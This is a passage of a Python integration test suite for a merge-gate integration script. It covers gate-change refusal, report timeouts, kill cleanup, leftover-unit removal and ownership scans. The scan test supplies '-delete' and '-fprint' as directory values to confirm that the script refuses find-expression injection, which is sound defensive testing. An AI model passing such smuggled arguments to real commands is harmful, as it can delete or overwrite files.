    jobs_report = json.loads((stamps / f"{git(lead, env, 'rev-parse', 'main')}.report.json").read_text())
    assert jobs_report["units"][-1]["budget"]["jobs"] == 3
    assert jobs_report["units"][-1]["budget"]["test_jobs"] == max(1, cpus // 3)
    assert "env_override=MERGE_GATE_JOBS" in (stamps / f"{git(lead, env, 'rev-parse', 'main')}.ok").read_text()
    # The report and the push helper run as the lead: a candidate changing either touches the gate.
    for path in ("scripts/merge-gate-report.py", "scripts/job_metrics.py"):
        name = "task/touch-" + Path(path).stem
        worker_branch(lead, env, name, {path: report_files[path] + "# changed\n"})
        rc, out = integrate(lead, env, name)
        assert rc == 1 and "refused: the candidate touches the gate" in out and path in out, out
        drop_worktrees(lead, env)

    # The push of main is refused: the run fails with git's status, and the report says fail (not pass).
    hook = origin / "hooks/pre-receive"
    hook.write_text("#!/bin/sh\necho refused by the test >&2\nexit 1\n")
    hook.chmod(0o755)
    worker_branch(lead, env, "task/push-refused", {"feature-5.txt": "five\n"})
    mode.write_text("pass")
    rc, out = integrate(lead, env, "task/push-refused")
    pushed = git(lead, env, "rev-parse", "main")
    assert rc != 0 and "refused by the test" in out, out
    refused = json.loads((stamps / f"{pushed}.report.json").read_text())
    assert refused["result"] == "fail" and refused["exit_status"] == rc, refused
    hook.unlink()
    drop_worktrees(lead, env)

    # main's push hangs: the report is stopped after LEAD_INTEGRATE_REPORT_TIMEOUT, the result and the exit stand.
    hang = tmp / "hang"
    hang.mkdir()
    signature = "def push(text: str, url: str = IMPORT_URL, timeout: float = 10.0) -> None:"
    assert report_files["scripts/job_metrics.py"].count(signature) == 1, "job_metrics.push changed: adjust the hanging push"
    hanging = report_files | {"scripts/job_metrics.py": report_files["scripts/job_metrics.py"].replace(
        signature, signature + "\n    import time\n    time.sleep(600)\n\n\ndef _unused(text, url=IMPORT_URL, timeout=10.0):")}
    env, origin, lead = setup_integration(hang, fake_gate_files("main") | hanging)
    worker_branch(lead, env, "task/hanging-push", {"feature-1.txt": "one\n"})
    (hang / "fake-gate.mode").write_text("pass")
    start = time.monotonic()
    rc, out = integrate(lead, dict(env, JOB_METRICS_URL="http://192.0.2.1:9/never", LEAD_INTEGRATE_REPORT_TIMEOUT="3"),
                        "task/hanging-push")
    assert rc == 0 and "main fast-forwarded" in out and time.monotonic() - start < 60, out
    assert "the run report did not finish within 3s and was stopped (the result stands)" in out, out

    # main's report script crashes: the integration's result does not change.
    other = tmp / "broken"
    other.mkdir()
    env, origin, lead = setup_integration(other, fake_gate_files("main") | {"scripts/merge-gate-report.py": "import sys\nsys.exit(9)\n"})
    worker_branch(lead, env, "task/broken-report", {"feature-1.txt": "one\n"})
    (other / "fake-gate.mode").write_text("pass")
    rc, out = integrate(lead, env, "task/broken-report")
    assert rc == 0 and "main fast-forwarded" in out, out
    assert not list((lead / ".local/merge-gate").glob("*.report.json"))
    (other / "fake-gate.mode").write_text("fail")
    worker_branch(lead, env, "task/broken-report-2", {"feature-2.txt": "two\n"})
    rc, out = integrate(lead, env, "task/broken-report-2")
    assert rc == 1 and "the main merge gate failed" in out, out


def marked_parser(who: str) -> str:
    """The parser with one line that records who ran it, with which option, on the lead's side (PARSER_MARK is the
    test's; a unit gets only its Environment= assignments, so nothing records there)."""
    text = STEPS.read_text()
    anchor = "\nimport yaml\n"
    assert text.count(anchor) == 1
    return text.replace(anchor, anchor + f'open(os.environ.get("PARSER_MARK", "/dev/null"), "a").write("{who} " + '
                                         '" ".join(a for a in sys.argv[1:] if a.startswith("--")) + "\\n")\n', 1)


def alive(pid: int) -> bool:
    try:
        state = Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()[0]
    except (FileNotFoundError, ProcessLookupError):
        return False
    return state != "Z"


def check_integration_killed(tmp: Path):
    """TASK-118 review, major 2 and minor 3: the lead's script killed while a steps unit runs.
    TERM: bash runs the trap when the unit's pipeline returns; cleanup() ends the cgroup sampler before the script exits.
    KILL: no cleanup; the sampler ends by itself (it is no longer the lead's child), the unit's output pipeline lives on
    without the locks' descriptors, so the next run takes both locks, stops the unit the killed run recorded (the
    stub's stop ends it) and removes the killed run's code copies and private directory."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    gate_root = Path(env["MERGE_GATE_ROOT"])
    stamps = lead / ".local/merge-gate"
    started, release = tmp / "unit.started", tmp / "unit.release"
    env["STUB_RELEASE"] = str(release)
    mode = tmp / "fake-gate.mode"

    def start(branch, extra):
        worker_branch(lead, env, branch, {f"{branch.split('/')[1]}.txt": "x\n"})
        for path in (started, release):
            path.unlink(missing_ok=True)
        mode.write_text("hang")
        log = open(tmp / f"{branch.split('/')[1]}.out", "w")
        # In a session of its own, adopted by the check's scope (TASK-122): the KILL below leaves its unit and output
        # pipeline alive on purpose, for the next run to stop; if the check fails or stops before that run, the
        # scope ends them (on 2026-12-07 such leftovers of failed runs still ran two hours later).
        proc = reaper.popen(["bash", str(INTEGRATE), branch], cwd=lead, env=dict(env, **extra),
                            stdin=subprocess.DEVNULL, stdout=log, stderr=subprocess.STDOUT)
        deadline = time.time() + 120
        samplers = []
        while time.time() < deadline and not (started.exists() and samplers):
            assert proc.poll() is None, (tmp / f"{branch.split('/')[1]}.out").read_text()
            time.sleep(0.2)
            samplers = list(stamps.glob(".private.*/main.steps.*.usage.sampler"))
        assert started.exists() and samplers, (tmp / f"{branch.split('/')[1]}.out").read_text()
        return proc, int(samplers[0].read_text())

    # TERM, with a sampling interval far longer than the cleanup: only cleanup() can have ended the sampler.
    proc, sampler = start("task/term", {"LEAD_INTEGRATE_SAMPLE_SECONDS": "30"})
    assert alive(sampler)
    proc.send_signal(signal.SIGTERM)
    time.sleep(0.5)
    release.write_text("")
    assert proc.wait(timeout=120) != 0
    assert not alive(sampler), "cleanup() ends the sampler before the lead exits"

    # KILL: nothing of the lead runs its cleanup.
    proc, sampler = start("task/kill", {})
    proc.kill()
    proc.wait(timeout=30)
    deadline = time.time() + 15
    while alive(sampler) and time.time() < deadline:
        time.sleep(0.2)
    assert not alive(sampler), "the sampler ends by itself once the lead is gone"
    assert not release.exists(), "the unit still runs"
    killed_unit = (gate_root / ".units").read_text().split()[-1]
    assert re.fullmatch(r"merge-gate-[0-9a-f]{12}-main-steps-%d-1\.service" % proc.pid, killed_unit), killed_unit
    (tmp / "units.loaded").write_text(f"{killed_unit} loaded active running x\n")
    left_copies = sorted(gate_root.glob("code.*"))
    left_private = sorted(stamps.glob(".private.*"))
    assert left_copies and left_private
    mode.write_text("pass")
    worker_branch(lead, env, "task/after-kill", {"after-kill.txt": "x\n"})
    rc, out = integrate(lead, env, "task/after-kill")
    assert rc == 0 and "main fast-forwarded" in out, out
    assert f"lead-integrate: stopped the leftover unit {killed_unit}" in out and release.exists(), out
    # ... and, at process level, nothing of the killed run is left (TASK-122 review, minor 9): its pipeline and the
    # unit's processes were adopted with its group, and the scope would otherwise end them silently at the check's end.
    adopted, deadline = reaper.current(), time.time() + 30
    while reaper.alive(adopted) and time.time() < deadline:
        time.sleep(0.2)
    left = reaper.alive(adopted)
    assert not left, f"the next integration left processes of the killed run: {left}"
    for path in left_copies + left_private:
        assert f"lead-integrate: removed the leftover {path}" in out and not path.exists(), out


def check_integration_candidate_skip(tmp: Path):
    """TASK-118 part 2, correction 1: the candidate's steps unit runs only when its executor differs from main's
    (scripts/merge-gate.sh or scripts/merge-gate-steps.py, mode or blob). Both steps units run the same candidate
    commit with the same plan, harness, ignore list and network, all made on the lead's side by main's parser and
    from main's tree; only the executor comes from the commit copy_gate copies. Every other check of a gate change
    stands: --accept-gate-change is still required."""
    report_files = {"scripts/merge-gate-report.py": REPORT.read_text(),
                    "scripts/job_metrics.py": (ROOT / "scripts/job_metrics.py").read_text()}
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | report_files)
    stamps = lead / ".local/merge-gate"

    def steps_units(name, files, units):
        worker_branch(lead, env, name, files)
        start = git(lead, env, "rev-parse", "main")
        rc, out = integrate(lead, env, name)
        assert rc != 0 and "refused: the candidate touches the gate" in out and git(lead, env, "rev-parse", "main") == start, out
        drop_worktrees(lead, env)
        before = len(gate_calls(tmp))
        rc, out = integrate(lead, env, name, "--accept-gate-change")
        assert rc == 0 and "main fast-forwarded" in out, out
        assert [c[0] for c in gate_calls(tmp)[before:]] == units, (name, gate_calls(tmp)[before:])
        merged = git(lead, env, "rev-parse", "main")
        return out, (stamps / f"{merged}.ok").read_text(), merged

    skip_line = "candidate_gate=skipped (executor identical)"
    # harness.yaml only: main's harness runs in both units and reads the candidate's harness.yaml from the same
    # checkout: one steps unit; the stamp and the report say why.
    out, stamp, merged = steps_units("task/harness-only", {"harness.yaml": TOY_HARNESS["harness.yaml"] + "verification: {}\n"},
                                     ["main"])
    assert skip_line in stamp.splitlines() and "summary_candidate_gate=" not in stamp, stamp
    assert "the candidate's gate is not run: scripts/merge-gate.sh scripts/merge-gate-steps.py are main's" in out, out
    report = json.loads((stamps / f"{merged}.report.json").read_text())
    assert report["candidate_gate"] == "skipped (executor identical)" and [u["label"] for u in report["units"]] == ["trusted", "main"]
    assert "- candidate gate: skipped (executor identical)" in (stamps / f"{merged}.report.md").read_text()
    # A workflow-only change: one steps unit. Both units would run the plan the lead's main parser derived from the
    # candidate's workflows (copy_gate's --emit takes nothing from the commit it copies), on the same checkout.
    out, stamp, _ = steps_units("task/workflow-only", {".forgejo/workflows/deploy.yml": "on: workflow_dispatch\njobs: {}\n"},
                                ["main"])
    assert skip_line in stamp.splitlines() and "gate_change=.forgejo/workflows/deploy.yml" in stamp, stamp
    # The executor changed: merge-gate.sh, or the parser beside it (the unit runs it: --cpu-budget, --check-tools):
    # two steps units, and no skip recorded.
    out, stamp, merged = steps_units("task/gate-sh", {"scripts/merge-gate.sh": FAKE_GATE.format(gate_id="candidate")},
                                     ["main", "candidate"])
    assert skip_line not in stamp and "summary_candidate_gate=merge-gate: PASS" in stamp, stamp
    assert json.loads((stamps / f"{merged}.report.json").read_text())["candidate_gate"] is None
    out, stamp, _ = steps_units("task/parser", {"scripts/merge-gate-steps.py": STEPS.read_text() + "\n# changed\n"},
                                ["candidate", "candidate"])  # main's stub since task/gate-sh calls itself so
    assert skip_line not in stamp and "summary_candidate_gate=merge-gate: PASS" in stamp, stamp
    # A run that skips the candidate's unit and then fails (here at the last full search) still reports the skip
    # (review of part 2, nit 1).
    before = git(lead, env, "rev-parse", "main")
    worker_branch(lead, env, "task/skip-then-fail", {"harness.yaml": TOY_HARNESS["harness.yaml"] + "# again\n"})
    (tmp / "fake-gate.mode").write_text("plant")
    rc, out = integrate(lead, env, "task/skip-then-fail", "--accept-gate-change")
    assert rc != 0 and "files of" in out and git(lead, env, "rev-parse", "main") == before, out
    failed = sorted(stamps.glob("*.report.json"), key=lambda p: p.stat().st_mtime)[-1]
    report = json.loads(failed.read_text())
    assert report["result"] == "fail" and report["candidate_gate"] == "skipped (executor identical)", report
    (tmp / "stray/planted").unlink()
    (tmp / "fake-gate.mode").write_text("pass")
    drop_worktrees(lead, env)
    # A link or a submodule in place of an executor file differs (its tree entry does): the candidate's unit is due,
    # copy_gate refuses the entry, nothing moves (review of part 2, nit 4).
    for name, kind in (("task/gate-link", "link"), ("task/gate-submodule", "submodule")):
        git(lead, env, "checkout", "-q", "-b", name, "origin/main")
        target = "scripts/merge-gate-steps.py" if kind == "submodule" else "scripts/merge-gate.sh"
        git(lead, env, "rm", "-q", "--cached", target)
        (lead / target).unlink()
        if kind == "link":
            (lead / target).symlink_to("merge-gate-steps.py")
            git(lead, env, "add", target)
        else:
            git(lead, env, "update-index", "--add", "--cacheinfo", f"160000,{before},{target}")
        git(lead, env, "commit", "-q", "-m", f"feat: the gate's {kind}")
        git(lead, env, "checkout", "-q", "-f", "main")
        calls = len(gate_calls(tmp))
        rc, out = integrate(lead, env, name, "--accept-gate-change")
        assert rc != 0 and git(lead, env, "rev-parse", "main") == before, (kind, out)
        assert "candidate_gate=" not in out and "the candidate's gate is not run" not in out, (kind, out)
        mode_text = "160000" if kind == "submodule" else "120000"
        assert f"refused: {target} in the candidate is not a regular file (mode {mode_text})" in out, (kind, out)
        assert len(gate_calls(tmp)) - calls == 1, "main's gate ran; the candidate's was due and its copy refused"
        drop_worktrees(lead, env)
    # Only the mode of the executor: the unit runs (identical means mode and blob).
    git(lead, env, "checkout", "-q", "-b", "task/gate-mode", "origin/main")
    (lead / "scripts/merge-gate.sh").chmod(0o755)
    commit_all(lead, env, "feat: the gate executable")
    git(lead, env, "checkout", "-q", "main")
    before = len(gate_calls(tmp))
    rc, out = integrate(lead, env, "task/gate-mode", "--accept-gate-change")
    assert rc == 0 and [c[0] for c in gate_calls(tmp)[before:]] == ["candidate", "candidate"], (out, gate_calls(tmp)[before:])


def check_integration_scans(tmp: Path):
    """TASK-118 part 2, correction 5: the full search for files of the gate account runs before the first unit and
    after the last, before anything is stamped or main moves; after each unit only the unit's write set (what its
    properties let it write outside its run directory) is searched, and pgrep before the next one. Each search's
    duration goes to the log and the report. A file planted outside the write set during a unit is still found by
    the last full search: nothing moves."""
    report_files = {"scripts/merge-gate-report.py": REPORT.read_text(),
                    "scripts/job_metrics.py": (ROOT / "scripts/job_metrics.py").read_text()}
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | report_files)
    stamps = lead / ".local/merge-gate"
    mode = tmp / "fake-gate.mode"
    searched = re.compile(r"^lead-integrate: searched (.+) for files of \S+ \((full|write-set), ([^)]+)\): \d+\.\ds$", re.M)

    worker_branch(lead, env, "task/scans", {"feature-1.txt": "one\n"})
    rc, out = integrate(lead, env, "task/scans")
    assert rc == 0 and "main fast-forwarded" in out, out
    scans = [(m.group(2), m.group(3), m.group(1)) for m in searched.finditer(out)]
    assert scans == [("full", "before the first unit", str(tmp / "stray")),
                     ("write-set", "after the trusted checks unit", str(tmp / "shm")),
                     ("write-set", "after the main steps unit", str(tmp / "shm")),
                     ("full", "after the last unit", str(tmp / "stray"))], scans
    assert out.index("(full, after the last unit)") < out.index("main fast-forwarded"), out
    report = json.loads((stamps / f"{git(lead, env, 'rev-parse', 'main')}.report.json").read_text())
    assert [(x["kind"], x["when"]) for x in report["scans"]] == [(k, w) for k, w, _ in scans], report["scans"]
    assert report["scan_seconds"] >= 0 and report["seconds_outside_units"] > 0, report
    assert "- the lead's searches for files of the gate account: 4 in " in (
        stamps / f"{git(lead, env, 'rev-parse', 'main')}.report.md").read_text()

    # Planted outside the write set during the main unit: the searches of the write set pass, the last full one
    # finds it, and main does not move.
    before = git(lead, env, "rev-parse", "main")
    worker_branch(lead, env, "task/plant", {"feature-2.txt": "two\n"})
    mode.write_text("plant")
    rc, out = integrate(lead, env, "task/plant")
    assert rc != 0 and f"files of {env['MERGE_GATE_USER']} exist outside" in out and str(tmp / "stray/planted") in out, out
    assert "(write-set, after the main steps unit)" in out and "(full, after the last unit)" in out, out
    assert git(lead, env, "rev-parse", "main") == before and "main fast-forwarded" not in out, out
    drop_worktrees(lead, env)
    (tmp / "stray/planted").unlink()
    # Planted in the write set: found right after the unit that wrote it, before the next unit.
    mode.write_text("plant-shm")
    rc, out = integrate(lead, env, "task/plant")
    assert rc != 0 and str(tmp / "shm/planted") in out and "(write-set, after the main steps unit)" in out, out
    assert "after the last unit" not in out and git(lead, env, "rev-parse", "main") == before, out
    drop_worktrees(lead, env)
    (tmp / "shm/planted").unlink()
    # A root that is not a plain absolute path (find would take a leading dash as an expression) or not an existing
    # directory (find would skip a typo with the exit status of a vanished file): refused, nothing moves (review
    # of part 2, minor). Any error of find but a file vanished below a root stops the run too.
    mode.write_text("pass")
    for extra, needle in (({"MERGE_GATE_WRITE_SET": str(tmp / "shmm")}, f"not an existing directory: {tmp / 'shmm'}"),
                          ({"MERGE_GATE_STRAY_ROOTS": str(tmp / "strayy")}, f"not an existing directory: {tmp / 'strayy'}"),
                          ({"MERGE_GATE_STRAY_ROOTS": "-delete"}, "is not a plain absolute path: -delete"),
                          ({"MERGE_GATE_WRITE_SET": f"{tmp / 'shm'} -fprint"}, "is not a plain absolute path: -fprint")):
        rc, out = integrate(lead, dict(env, **extra), "task/plant")
        assert rc != 0 and needle in out and git(lead, env, "rev-parse", "main") == before, (extra, out)
        assert "main fast-forwarded" not in out
        drop_worktrees(lead, env)
    rc, out = integrate(lead, dict(env, MERGE_GATE_STRAY_ROOTS="-delete"), "task/plant")
    assert "lead-integrate: running" not in out, "a bad full-search root stops the run before any unit"
    drop_worktrees(lead, env)
    if os.geteuid() != 0:  # root reads a mode-000 directory
        closed = tmp / "stray/closed"
        closed.mkdir(mode=0)
        try:
            rc, out = integrate(lead, env, "task/plant")
            assert rc != 0 and "Permission denied" in out and "cannot search for files of" in out, out
            assert git(lead, env, "rev-parse", "main") == before
        finally:
            closed.chmod(0o700)
            closed.rmdir()
        drop_worktrees(lead, env)


def check_integration_main_parser(tmp: Path):
    """TASK-118 review, major 1: outside bootstrap every lead-side call of the parser runs main's, also after copy_gate
    has copied an accepted candidate's gate (its parser differs) and while the candidate's unit runs: --emit,
    --unit-network, --cpu-budget (the budget read during the unit) and --check-maps-patch (the candidate's unit returned
    a stale-maps patch). The candidate's parser runs only inside its unit, as the gate account."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | {"scripts/merge-gate-steps.py": marked_parser("main")})
    mark = tmp / "parser.mark"
    env["PARSER_MARK"] = str(mark)
    worker_branch(lead, env, "task/parser", {"feature-2.txt": "two\n",
                                             "scripts/merge-gate.sh": FAKE_GATE.format(gate_id="candidate"),
                                             "scripts/merge-gate-steps.py": marked_parser("candidate")})
    (tmp / "fake-gate.mode").write_text("maps-candidate")
    rc, out = integrate(lead, env, "task/parser", "--accept-gate-change")
    assert rc == 0 and "(attempt 2)" in out, out
    assert [c[0] for c in gate_calls(tmp)] == ["main", "candidate", "main", "candidate"], gate_calls(tmp)
    calls = mark.read_text().splitlines()
    assert {line.split()[0] for line in calls} == {"main"}, [c for c in calls if not c.startswith("main ")]
    options = {word for line in calls for word in line.split()[1:]}
    assert {"--emit", "--unit-network", "--cpu-budget", "--check-maps-patch"} <= options, options
    # The candidate's unit got its own code copy: its gate and its parser, beside main's harness.
    assert any(c[0] == "candidate" for c in gate_calls(tmp))


def check_integration_leftovers(tmp: Path):
    """TASK-118: an interrupted integration (the lead's script killed, the machine rebooted) never reached its cleanup.
    The next one removes what such a run left of its own kind, and nothing else: the gate units it started (only names
    of the form lead-integrate.sh gives them), the code copies (code.XXXXXX, the lead's own directories, read-only as
    copy_gate leaves them) and its private directory beside the stamps (.private.XXXXXX). A second integration of
    another checkout on the same gate tree is refused while one runs (the gate tree's own lock)."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    gate_root = Path(env["MERGE_GATE_ROOT"])
    stamps = lead / ".local/merge-gate"
    stamps.mkdir(parents=True)
    # What an interrupted run leaves: a code copy as copy_gate makes it (2550 directories, 0440 files), its private
    # directory, a unit still running. Beside them what is not its kind: another name, a link, another unit.
    copy = gate_root / "code.Ab12Cd"
    (copy / "plan").mkdir(parents=True)
    for path in (copy / "merge-gate.sh", copy / "plan/plan.tsv"):
        path.write_text("left\n")
        path.chmod(0o440)
    for path in (copy / "plan", copy):
        path.chmod(0o2550)
    (gate_root / "code.notes").write_text("not a copy\n")
    (gate_root / "code.keep").mkdir()  # a directory, but not a name mktemp gives (code.XXXXXX)
    (gate_root / "code.Zz99Yy").symlink_to(tmp / "stray")
    private = stamps / ".private.Qq11Ww"
    private.mkdir()
    (private / "units.tsv").write_text("left\n")
    (stamps / ".private.keep").mkdir()
    # Units: one this gate root started (in its record), one another gate root started (a relocated install, in that
    # root's record), one run by hand (a gate name in no record), the role's probe, a name of another form, and a
    # recorded name whose label lead-integrate.sh never gives.
    left_unit = "merge-gate-0123456789ab-main-steps-4242-1.service"
    other_unit = "merge-gate-0123456789ab-candidate-steps-5151-2.service"
    hand_unit = "merge-gate-0123456789ab-trusted-checks-6262-1.service"
    odd_label = "merge-gate-0123456789ab-other-steps-7373-1.service"
    (tmp / "units.loaded").write_text("".join(f"{u} loaded active running x\n" for u in (
        left_unit, other_unit, hand_unit, odd_label, "merge-gate-budget-probe.service",
        "merge-gate-0123456789ab-main-steps-x-1.service")))
    (gate_root / ".units").write_text(f"{left_unit}\n{odd_label}\n")
    (gate_root / ".units").chmod(0o640)
    other_root = tmp / "merge-gate-relocated"
    other_root.mkdir()
    other_root.chmod(0o2750)
    (other_root / ".units").write_text(f"{other_unit}\n")
    (other_root / ".units").chmod(0o640)
    worker_branch(lead, env, "task/after-interruption", {"feature-1.txt": "one\n"})
    # The record and the lock are checked like the gate root's other entries: writable by the gate's group, refused.
    (gate_root / ".units").chmod(0o660)
    rc, out = integrate(lead, env, "task/after-interruption")
    assert rc != 0 and f"{gate_root}/.units is " in out and "refusing to run the gate" in out, out
    (gate_root / ".units").chmod(0o640)
    # A failed listing of the units (the manager busy) stops the run before anything is stopped or the record emptied
    # (review round 2, minor 1): the next run can still stop the unit.
    (tmp / "list.fail").touch()
    rc, out = integrate(lead, dict(env, STUB_LIST_FAIL=str(tmp / "list.fail")), "task/after-interruption")
    assert rc != 0 and "could not list the merge-gate units (systemctl list-units failed): nothing stopped" in out, out
    assert (gate_root / ".units").read_text() == f"{left_unit}\n{odd_label}\n" and not (tmp / "units.stopped").exists()
    assert "lead-integrate: running" not in out
    rc, out = integrate(lead, env, "task/after-interruption")
    assert rc == 0 and "main fast-forwarded" in out, out
    assert f"lead-integrate: stopped the leftover unit {left_unit}" in out, out
    assert (tmp / "units.stopped").read_text().splitlines() == [left_unit], (tmp / "units.stopped").read_text()
    # Stopped as root with root's systemctl, never through the test's override (MERGE_GATE_SYSTEMCTL).
    sudo_lines = (tmp / "sudo.log").read_text().splitlines()
    assert f"-n systemctl stop -- {left_unit}" in sudo_lines, [l for l in sudo_lines if "stop" in l]
    assert not any("stubs/systemctl" in line for line in sudo_lines), sudo_lines
    # The record now holds only this run's units (the leftover is gone from it).
    assert left_unit not in (gate_root / ".units").read_text().splitlines()
    assert all(re.fullmatch(r"merge-gate-[0-9a-f]{12}-(trusted|main)-(checks|steps)-\d+-1\.service", u)
               for u in (gate_root / ".units").read_text().splitlines()), (gate_root / ".units").read_text()
    # The other gate root's integration stops its own unit, and still not the hand-run one.
    worker_branch(lead, env, "task/relocated", {"feature-3.txt": "three\n"})
    rc2, out2 = integrate(lead, dict(env, MERGE_GATE_ROOT=str(other_root)), "task/relocated")
    assert rc2 == 0 and f"lead-integrate: stopped the leftover unit {other_unit}" in out2, out2
    assert (tmp / "units.stopped").read_text().splitlines() == [left_unit, other_unit], (tmp / "units.stopped").read_text()
    assert f"lead-integrate: removed the leftover {copy}" in out and not copy.exists(), out
    assert f"lead-integrate: removed the leftover {private}" in out and not private.exists(), out
    assert (gate_root / "code.notes").is_file() and (gate_root / "code.Zz99Yy").is_symlink() and (tmp / "stray").is_dir()
    assert (gate_root / "code.keep").is_dir(), "a directory named otherwise than mktemp names it is not this script's"
    assert (stamps / ".private.keep").is_dir(), "a name mktemp does not make is not this script's"
    # Only the lead's own leftovers (-O): no test can make an entry of another owner here, so the source pins it.
    script = INTEGRATE.read_text()
    assert script.count("&& -d $leftover && ! -L $leftover && -O $leftover ]] || continue") == 2, "both leftover loops test -O"
    # This run left nothing of its own: no code copy, no private directory.
    assert sorted(p.name for p in gate_root.glob("code.*")) == ["code.Zz99Yy", "code.keep", "code.notes"], list(gate_root.iterdir())
    assert sorted(p.name for p in stamps.glob(".private.*")) == [".private.keep"], list(stamps.iterdir())
    # One integration per gate tree: its lock held (as by another checkout's run), the run is refused before anything.
    worker_branch(lead, env, "task/locked", {"feature-2.txt": "two\n"})
    with open(gate_root / ".integrate.lock", "a") as handle:
        import fcntl
        fcntl.flock(handle, fcntl.LOCK_EX | fcntl.LOCK_NB)
        rc, out = integrate(lead, env, "task/locked")
    assert rc == 1 and f"another integration is using {gate_root}" in out, out
    assert "lead-integrate: running" not in out


MOUNTINFO_VISIBLE = "22 1 0:21 / /proc rw,nosuid,nodev,noexec,relatime shared:12 - proc proc rw\n"
MOUNTINFO_HIDDEN = "22 1 0:21 / /proc rw,nosuid,nodev,noexec,relatime shared:12 - proc proc rw,hidepid=invisible,subset=pid\n"
INITIAL_PIDNS = "pid:[4026531836]"


def check_integration_worktree_lifecycle(tmp: Path):
    """Work package 590: each worktree lead-integrate.sh makes is recorded (.local/merge-gate/worktrees.tsv). A run
    never removes the worktrees of earlier runs (it records an interrupted one and counts the others). After a pass it
    releases its own by a checked removal without --force, which may fail without failing the integration (#831: the
    default, as main removed it); LEAD_INTEGRATE_RELEASE_WORKTREE=no keeps it, any other value but yes too, with a
    note. A failed run's worktree is kept and recorded. `prepare` makes a recorded review worktree; a failed prepare
    records no commit (#831)."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    stamps = lead / ".local/merge-gate"
    table = stamps / "worktrees.tsv"
    mode = tmp / "fake-gate.mode"
    keep = dict(env, LEAD_INTEGRATE_RELEASE_WORKTREE="no")
    odd = dict(env, LEAD_INTEGRATE_RELEASE_WORKTREE="maybe")

    def rows():
        return [line.split("\t") for line in table.read_text().splitlines()] if table.exists() else []

    def states(path):
        return [r[2] for r in rows() if r[1] == str(path)]

    def registered():
        return [line.split(" ", 1)[1] for line in git(lead, env, "worktree", "list", "--porcelain").splitlines()
                if line.startswith("worktree ")][1:]

    assert "worktree remove --force" not in INTEGRATE.read_text(), "no forced removal as a routine"
    # A git first on PATH whose `worktree remove` fails while a flag file exists (every other call: the real git)
    real_git = shutil.which("git", path=env["PATH"])
    remove_fails = tmp / "remove-fails"
    reset_fails = tmp / "reset-fails"
    (tmp / "stubs/git").write_text(f"""#!/bin/bash
if [[ -e {remove_fails} && " $* " == *" worktree remove "* ]]; then echo "fatal: simulated" >&2; exit 128; fi
if [[ -e {reset_fails} && " $* " == *" reset -q --hard "* ]]; then echo "fatal: simulated reset" >&2; exit 128; fi
exec {real_git} "$@"
""")
    (tmp / "stubs/git").chmod(0o755)

    # 1. A failed gate run: its worktree kept and recorded failed, with the work package its ref names
    worker_branch(lead, env, "worker/wp-41", {"feature-41.txt": "one\n"})
    mode.write_text("fail")
    rc, out = integrate(lead, env, "worker/wp-41")
    assert rc != 0 and "worktree kept" in out, out
    (failed,) = registered()
    assert states(failed)[0] == "running" and states(failed)[-1].startswith("failed: the main merge gate failed"), rows()
    first = next(r for r in rows() if r[1] == failed)
    assert first[3] == "candidate" and first[4] == "worker/wp-41" and first[7] == "41", first

    # 2. A pass, default: an interrupted run (recorded running, its process gone) is recorded so; the earlier worktrees
    # are counted, none removed; its own is released (checked, no --force), recorded running, integrated, released.
    ghost = lead / ".local/integrate/ghost"
    with open(table, "a") as handle:
        handle.write(f"{int(time.time())}\t{ghost}\trunning\tcandidate\tworker/x\t-\t-\t-\t999999999\n")
    mode.write_text("pass")
    worker_branch(lead, env, "worker/wp-42", {"feature-42.txt": "two\n"})
    rc, out = integrate(lead, env, "worker/wp-42")
    assert rc == 0 and "pushed main" in out, out
    assert f"the run of {ghost} was interrupted: recorded" in out and states(ghost)[-1] == "interrupted", out
    assert "worktrees of earlier runs: releasable 0, kept 1 (nothing removed here" in out, out
    assert registered() == [failed], ("its own worktree released, the failed one kept", out)
    (own42,) = {r[1] for r in rows()} - {failed, str(ghost)}
    assert states(own42) == ["running", "integrated", "released"] and f"worktree {own42} removed" in out, (out, rows())
    assert "LEAD_INTEGRATE_RELEASE_WORKTREE" not in out.split("environment overrides", 1)[-1].split("\n", 1)[0]

    # 3. Default, and its own removal fails: the integration still succeeds, the worktree kept and recorded; the earlier
    # ones are still not removed by an integration.
    remove_fails.touch()
    worker_branch(lead, env, "worker/wp-43", {"feature-43.txt": "three\n"})
    rc, out = integrate(lead, env, "worker/wp-43")
    assert rc == 0 and "pushed main" in out, out
    assert "worktrees of earlier runs: releasable 0, kept 1 (nothing removed here" in out, out
    assert "worktree kept:" in out and "git worktree remove: fatal: simulated" in out, out
    (own43,) = [p for p in registered() if p != failed]
    assert states(own43)[-2] == "integrated" and states(own43)[-1].startswith("release-failed: git worktree remove"), rows()
    assert git(lead, env, "rev-parse", "main") == git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    remove_fails.unlink()

    # 4. LEAD_INTEGRATE_RELEASE_WORKTREE=no: its own kept, recorded integrated, the override named; the earlier
    # release-failed one (its HEAD in main) is releasable now, and still not removed by an integration.
    worker_branch(lead, env, "worker/wp-44", {"feature-44.txt": "four\n"})
    rc, out = integrate(lead, keep, "worker/wp-44")
    assert rc == 0 and "pushed main" in out, out
    assert "environment overrides" in out and "LEAD_INTEGRATE_RELEASE_WORKTREE" in out, "named as an override"
    assert "worktrees of earlier runs: releasable 1, kept 1 (nothing removed here" in out, out
    (own44,) = [p for p in registered() if p not in (failed, own43)]
    assert f"worktree kept: {own44} (LEAD_INTEGRATE_RELEASE_WORKTREE=no" in out and states(own44)[-1] == "integrated", out
    # any other value: kept too, with a note
    worker_branch(lead, env, "worker/wp-45", {"feature-45.txt": "five\n"})
    rc, out = integrate(lead, odd, "worker/wp-45")
    assert rc == 0 and "NOTE worktree kept:" in out and "neither yes nor no" in out, out
    (own45,) = [p for p in registered() if p not in (failed, own43, own44)]
    assert states(own45)[-1] == "integrated", rows()
    # a /proc that may hide processes (the gate's own unit, #831): the release refuses, the integration still passes
    (tmp / "mountinfo.hidden").write_text(MOUNTINFO_HIDDEN)
    worker_branch(lead, env, "worker/wp-46", {"feature-46.txt": "six\n"})
    rc, out = integrate(lead, dict(env, LEAD_WORKTREES_MOUNTINFO=str(tmp / "mountinfo.hidden")), "worker/wp-46")
    assert rc == 0 and "pushed main" in out and "worktree kept:" in out, out
